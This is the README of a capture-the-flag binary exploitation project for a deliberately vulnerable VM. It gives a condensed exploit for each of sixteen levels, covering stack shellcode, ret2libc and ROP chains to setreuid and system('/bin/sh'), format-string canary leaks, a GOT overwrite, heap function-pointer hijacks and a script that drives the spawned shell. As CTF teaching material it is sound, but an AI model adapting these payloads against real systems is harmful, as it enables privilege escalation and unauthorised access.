# RainFall

Binary exploitation on a deliberately vulnerable x86-64 VM. Each level is a SUID
binary owned by `flagNN`; exploiting it lets you read `/home/flagNN/.pass`, which
is the SSH password for the next level. 11 mandatory levels (`level00`–`level10`,
the last a boss fight) plus 5 bonus levels (`bonus01`–`bonus05`).

This README is the map. Every exploit is a single `exploit.py`, and because each
one bundles the actual attack with a lot of identical process-driving plumbing,
this document pulls the **clean core** of each level out of that plumbing so you
can read the idea in a few lines, then points you at the full per-level writeup.

- [Repository layout](#repository-layout)
- [How to run](#how-to-run)
- [Anatomy of an `exploit.py`](#anatomy-of-an-exploitpy) — the 3 zones every file is split into
- [Portable libc/gadget resolution](#portable-libcgadget-resolution) — shared, explained once
- [Shared delivery harness](#shared-delivery-harness) — shared, explained once
- [Level-by-level core](#level-by-level-core) — the distilled exploit for each level
- [Summary table](#summary-table)

---

## Repository layout

```
rainfall/
├── README.md                 ← you are here
├── run_all.sh                ← solve every level in order, print all flags
├── passwords.txt             ← levelNN -> SSH password (seeds run_all.sh)
├── level00/
│   ├── level00.md            ← full writeup: protections, bug, offset, Q&A
│   ├── flag                  ← the 32-char flag recovered for this level
│   └── resources/
│       ├── exploit.py        ← the exploit (CORE + shared harness, commented)
│       └── run.sh            ← scp exploit.py to the VM and run it over SSH
├── level01/ … level10/       ← same structure
└── bonus01/ … bonus05/       ← same structure
```

> The exploits are designed to run **on the VM**, as the `levelNN` user. The target
> binaries live at `/home/levelNN/<name>` and are never copied into this repo
> (the subject forbids committing binaries). `run.sh` copies `exploit.py` to the
> VM and executes it there.

---

## How to run

The VM listens for SSH on port `4242`. Find its IP from VirtualBox NAT (often
reachable as `127.0.0.1` with a forwarded port). Passwords are supplied through
the `SSHPASS` environment variable, never hard-coded.

### One level

```bash
SSHPASS='<password for levelNN>' ./levelNN/resources/run.sh [host] [port]
```

`run.sh` reads the user (`levelNN`) from its own path, `scp`s `exploit.py` to the
VM, runs `python3 ~/.rf_exploit.py` there, and cleans up. It prints the level's
`.pass` (the next level's password) to stdout.

> **Why `scp` and not `cat > file`?** `sshpass` injects the password through a
> PTY; redirecting a local file into `ssh`'s stdin collides with that PTY and auth
> fails. `scp` uses no stdin, so `sshpass` works.

### Every level at once

```bash
./run_all.sh [host] [port]
```

`run_all.sh` walks `level00 → level10 → bonus01 → bonus05`. It seeds the first
password from `passwords.txt` (which only needs to contain `level00  level00`)
and then **carries each recovered flag forward as the next level's password** — so
one run chains the whole ladder. Timing-sensitive levels are retried
(`RETRIES`, default 3) and each level is bounded by `TIMEOUT` (default 300s):

```bash
RETRIES=5 TIMEOUT=600 ./run_all.sh 127.0.0.1 4242
```

Dependencies on the VM: `python3`, and for the ret2libc/heap levels `nm`
(binutils); `level08` additionally wants a `pop rdx` gadget **or** the
`one_gadget` tool. On your host you only need `ssh`, `scp`, and `sshpass`.

---

## Anatomy of an `exploit.py`

Every script mixes the real attack with identical boilerplate. To make the real
attack easy to find, each file is split into labelled zones with banner comments:

| Banner in the file | What it is | Read it… |
| --- | --- | --- |
| `-- portable resolution --` | libc base, symbols, ROP gadgets, `/bin/sh` — found at runtime, no hard-coded addresses | once, [below](#portable-libcgadget-resolution) |
| `===== CORE EXPLOIT (this level) =====` | the **only** level-specific part: offset, leak format, payload layout, ROP chain / shellcode | per level, [below](#level-by-level-core) |
| `-- delivery harness --` | spawn the target, (leak →) send payload → drive the shell → scrape the flag | once, [below](#shared-delivery-harness) |

So to understand a level, jump to its `CORE EXPLOIT` banner. The two shared zones
are identical in spirit everywhere and are explained once in the next two sections.

---

## Portable libc/gadget resolution

The mandatory chain runs with **ASLR off**, so a library mapped in our own process
sits at the same base in the target. Rather than bake in addresses, the ret2libc
and heap levels compute everything at runtime — the same exploit keeps working if
the VM's libc is swapped:

```python
def self_libc():                       # our libc load base == the target's (ASLR off)
    for ln in open("/proc/self/maps"):
        if "libc.so.6" in ln:
            return ln.split()[-1], int(ln.split("-", 1)[0], 16)   # (path, base)

LIBC, base = self_libc()
libc = open(LIBC, "rb").read()

def sym(name):                         # dynamic symbol -> absolute address
    for ln in subprocess.check_output(["nm", "-D", LIBC]).decode().splitlines():
        f = ln.split()
        if len(f) >= 3 and f[-1].split("@")[0] == name:
            return base + int(f[0], 16)

def gadget(pat):                       # first 0x0a-free match of the opcode bytes
    i = libc.find(pat)                 #   e.g. b"\x5f\xc3" = `pop rdi ; ret`
    ...                                #   (harder levels restrict this to exec segments)

SETREUID, SYSTEM = sym("setreuid"), sym("system")
BIN_SH           = base + libc.find(b"/bin/sh\x00")
```

The binary's own fixed addresses (GOT slots, `relay_buf`, `leave;ret`) are read
straight from the ELF because the binaries are **not PIE**.

Two recurring constraints shape every payload:

- **`0x0a`-free.** `gets()`/`fgets()` stop at a newline, so no payload byte may be
  `0x0a`. Gadgets and addresses are filtered to avoid it; a leaked canary that
  contains `0x0a` just triggers a fresh run.
- **16-byte stack alignment.** Modern libc `system()` executes a `movaps` that
  faults unless `RSP % 16 == 0`. The chains insert 0, 1, or 2 extra `ret` gadgets
  (`nalign` / `lead` / `inner`) and try the combinations until one lands.

---

## Shared delivery harness

Each level is driven the same way through a pipe. Stripped to its essence:

```python
p = subprocess.Popen([TARGET], stdin=PIPE, stdout=PIPE, stderr=STDOUT, bufsize=0)

# (canary-leak levels) stage 1 — leak in the SAME process (the canary is per-process)
p.stdin.write(LEAK_FMT + b"\n")                 # e.g. b"%15$p"
canary = parse_hex(read_until(b"<prompt>"))

# stage 2 — the overflow
p.stdin.write(payload + b"\n")

# stage 3 — we now have a shell running as flagNN; tell it to print the flag
time.sleep(0.3)                                 # let /bin/sh come up first
p.stdin.write(b"id; cat /home/flagNN/.pass; echo ===DONE===\n")

out  = read_to_eof()
flag = re.search(rb"[a-z0-9]{32}", out)         # 32 lowercase-hex chars
```

Why the real files look busier than this:

- **Single-byte reader thread + `wait(pattern)`.** The programs print interactive
  prompts; we must read the leak *before* sending the overflow and can't block on a
  fixed-size read. A background thread drains stdout and `wait()` polls it for the
  next prompt.
- **The `time.sleep` before driving the shell.** The vulnerable `read()`/`gets()`
  can buffer-swallow our command before `/bin/sh` is actually running, so we pause.
- **`env={}` on the early levels.** Emptying the environment pins the stack layout,
  so an address that was measured (level02) or scanned (level00) stays valid under
  `run.sh`'s non-interactive SSH.
- **`===SHELL===` / `===DONE===` markers + a 32-hex regex** make flag extraction
  robust against banner noise.

Everything below is just a different **CORE** plugged into this same harness.

---

## Level-by-level core

Each entry is the distilled exploit — exactly what changes between levels. `pNN`
means pack as little-endian 64-bit; `canary`/`binsh`/`setreuid`/`system` come from
the resolution step above. Full reasoning (protections, offsets, disassembly) is
in each level's own `levelNN.md`.

### level00 — `case` · stack overflow + shellcode ([writeup](level00/level00.md))

`gets()` with no bounds check, NX off, ASLR off. Drop shellcode on the stack and
brute-force the return address into a NOP sled.

```python
SC = b"\xeb\x15\x5f..."                       # execve("/bin/cat", "/home/flag00/.pass")
payload = b"\x90"*88 + p64(ret) + b"\x90"*512 + SC   # pad(88) + RIP + NOP sled + SC
# `ret` is walked downward from the stack top (/proc/self/maps) until it hits the sled.
# cat keeps euid=flag00, so no setreuid and no shell-input needed.
```

### level01 — `ono` · ret2win ([writeup](level01/level01.md))

A hidden function does the privilege work for us; just return into it.

```python
payload = b"A"*72 + p64(0x401292)    # offset 72 -> maintenance_exec(): setreuid + /bin/sh
```

### level02 — `dixie` · shellcode in `argv[0]` ([writeup](level02/level02.md))

The stack is non-executable-free here; smuggle the shellcode in as `argv[0]`, which
lands at a known stack address, and return to it.

```python
SC = b"..."                           # execve("/bin//sh", "-p")  (-p keeps euid=flag02)
overflow = p64(SC_ADDR)*8 + b"\x78"   # overwrite saved rbp/ret with SC_ADDR
subprocess.Popen([SC], executable="/home/level02/dixie", env={})   # argv[0] IS the shellcode
```

### level03 — `armitage` · ret2libc ([writeup](level03/level03.md))

```python
chain = (p64(POP_RDI)+p64(1020) + p64(POP_RSI)+p64(1020) + p64(setreuid) +
         p64(POP_RDI)+p64(binsh) + p64(system))
payload = b"JOB:" + b"A"*(136-4) + chain      # "JOB:" satisfies validate_job; offset 136
```

### level04 — `riviera` · format string → GOT overwrite ([writeup](level04/level04.md))

`printf(tag)` is called twice. The first call rewrites `printf@GOT` to point at
`execvp`; the second becomes `execvp(tag)` and runs a helper we planted on `PATH`
whose filename *is* the tag.

```python
# overwrite the low 3 bytes of printf@GOT with &execvp, using positional writes
TAG = b"%1$<b0>c%10$hhn%1$<w-b0>c%11$hn"       # this string is also the helper's filename
msg = p64(0x404010) + p64(0x404011)            # positional args 10/11 -> GOT, GOT+1
```

### level05 — `wintermute` · ret2libc ([writeup](level05/level05.md))

```python
chain = (p64(POP_RDI)+p64(1022) + p64(POP_RSI)+p64(1022) + p64(setreuid) +
         p64(POP_RDI)+p64(binsh) + p64(system))
payload = b"A"*120 + chain                     # offset 120
```

### level06 — `3jane` · format-string canary leak + ret2libc ([writeup](level06/level06.md))

First canary leak of the chain — leak and overflow share one process.

```python
send(b"%15$p") -> canary
payload = b"A"*136 + p64(canary) + b"B"*8 + chain   # chain = setreuid(1023)+system
```

### level07 — `sprawl` · canary leak + `fread`-length overflow ([writeup](level07/level07.md))

The length field for a `fread` is attacker-controlled; set it huge to overflow.

```python
send(b"%23$p") -> canary
send(b"deadbeef %04x 0000" % 0x100)            # fread count = 0x100 (bypasses the size check)
payload = (b"A"*72 + p64(canary) + b"B"*8 + rop).ljust(0x100, b"C")
# rop = RET*lead + setreuid(1024) + RET*inner + system   (movaps alignment)
```

### level08 — `maelcum` · canary leak + stack pivot ([writeup](level08/level08.md))

The vulnerable stack is a tiny `.bss` buffer, so pivot `RSP` onto the global
`relay_buf` where the real chain was placed, and finish with an `execve`-family
call (the small stack can't host `system()`).

```python
send(b"%p %p ...") -> canary
first  = b"RELAY:<len>".ljust(40,b"A") + p64(canary) + p64(relay_buf) + p64(leave_ret)
second = p64(0) + rop     # rop = setreuid(1025) + execve("/bin/sh",0,0)   (or a one_gadget)
# saved rbp=&relay_buf + `leave;ret` moves RSP into relay_buf
```

### level09 — `neuromancer` · canary leak + `gets` overflow ([writeup](level09/level09.md))

```python
send(b"%13$p %14$p ... %18$p") -> canary
payload = b"A"*136 + p64(canary) + b"B"*8 + rop     # setreuid(1026)+system, 0x0a-free
```

### level10 — `tessier` · **boss** · canary leak + `gets` overflow ([writeup](level10/level10.md))

Same shape as level09, but the leak format string must fit `fgets(0x20)` (31 bytes).

```python
send(b"%9$p %10$p ... %13$p") -> canary          # must fit 31 bytes
payload = b"A"*72 + p64(canary) + b"B"*8 + rop     # setreuid(1027)+system
```

### bonus01 — `zion` · heap overflow → function-pointer hijack ([writeup](bonus01/bonus01.md))

tcache feng-shui puts a data block right before a metadata block; overflow into its
`on_free` function pointer.

```python
payload = b"A"*0x48 + p64(0x31) + b"/bin/sh\x00" + b"B"*0x10 + p64(system)
# overruns meta1->on_free (off 0x68); free_block(1) -> system("/bin/sh"). main() already setreuid'd.
```

### bonus02 — `flatline` · use-after-free + overflow → hijack ([writeup](bonus02/bonus02.md))

```python
payload = b"/bin/sh\x00".ljust(0x40, b"A") + p64(system)
# update(0)'s read overruns execute@+0x68; run(0) -> system("/bin/sh")
```

### bonus03 — `sendai` · command protocol + fmt leak + `gets` ROP ([writeup](bonus03/bonus03.md))

```python
"CONNECT:0" ; "SEND:0" + b"%28$p..%41$p"  -> canary (field %33$p)
"SEND:0"    + b"A"*136 + p64(canary) + b"B"*8 + rop      # setreuid(1030)+system
"QUIT"      # returns into the chain
```

### bonus04 — `matrix` · textbook `gets` ret2libc (no canary, no PIE) ([writeup](bonus04/bonus04.md))

```python
payload = b"A"*0x78 + rop     # setreuid(1031)+system; first 4 bytes != a command -> returns into rop
```

### bonus05 — `environ` · fmt leak + `gets` ROP · final ([writeup](bonus05/bonus05.md))

Two bugs in two functions, joined by the per-process canary.

```python
send(b"%13$p.%14$p.%15$p.%16$p.%17$p") -> canary (field %15$p)
payload = b"A"*0x58 + p64(canary) + b"B"*8 + rop        # setreuid(1032)+system
```

---

## Summary table

| Level | Binary | Technique | Bug | Offset | Canary | NX | PIE |
| --- | --- | --- | --- | --- | :-: | :-: | :-: |
| 00 | `case` | shellcode on stack | `gets` BOF | 88 | – | – | – |
| 01 | `ono` | ret2win | `gets` BOF | 72 | – | ✔ | – |
| 02 | `dixie` | shellcode in `argv[0]` | `gets` BOF | spray¹ | – | – | – |
| 03 | `armitage` | ret2libc | `gets` BOF | 136 | – | ✔ | – |
| 04 | `riviera` | format string → GOT=`execvp` | `printf(tag)` | – | – | ✔ | – |
| 05 | `wintermute` | ret2libc | `gets` BOF | 120 | – | ✔ | – |
| 06 | `3jane` | canary leak + ret2libc | fmt leak + `gets` BOF | 136 | ✔ | ✔ | – |
| 07 | `sprawl` | canary leak + `fread` BOF | fmt leak + `fread` len | 72 | ✔ | ✔ | – |
| 08 | `maelcum` | canary leak + stack pivot | fmt leak + `read` BOF | 40 | ✔ | ✔ | – |
| 09 | `neuromancer` | canary leak + ret2libc | fmt leak + `gets` BOF | 136 | ✔ | ✔ | – |
| 10 | `tessier` | **boss** · canary leak + ret2libc | fmt leak + `gets` BOF | 72 | ✔ | ✔ | – |
| b01 | `zion` | heap overflow → fptr hijack | heap BOF | – | ✔² | ✔ | ✔ |
| b02 | `flatline` | UAF + overflow → fptr hijack | UAF + heap BOF | – | ✔² | ✔ | ✔ |
| b03 | `sendai` | protocol + fmt leak + ROP | fmt leak + `gets` BOF | 136 | ✔ | ✔ | ✔ |
| b04 | `matrix` | ret2libc (no canary) | `gets` BOF | 0x78 | – | ✔ | – |
| b05 | `environ` | fmt leak + ROP · final | fmt leak + `gets` BOF | 0x58 | ✔ | ✔ | ✔ |

> ¹ level02 sprays `SC_ADDR` 8× over the saved-rbp/return region instead of using a
> single exact offset, so the return slot is hit without measuring it.
>
> ² bonus01/bonus02 do have a stack canary, but the stack is never smashed (the bug is
> on the heap), so it is irrelevant.
>
> **ASLR is off and CET is unenforced on every one of the 16 levels** — ASLR via the
> VM's `randomize_va_space=0`, and CET because the CPU lacks SHSTK/IBT even on the
> binaries that advertise it. That is exactly what lets `ret`/ROP run and makes
> `self_libc()`'s "our base == the target's base" trick valid, so neither earns a column.
>
> **NX** is off only on level00 and level02 (executable stack → stack shellcode);
> everywhere else it is on and defeated by code reuse / ret2libc.
>
> **RELRO** is only called out where it changes the attack: level04 is **Partial**
> (writable GOT — the format-string target), while bonus01–bonus03 are **Full RELRO**
> (read-only GOT), which is why those hijack a heap function pointer or use stack ROP
> instead of overwriting the GOT.
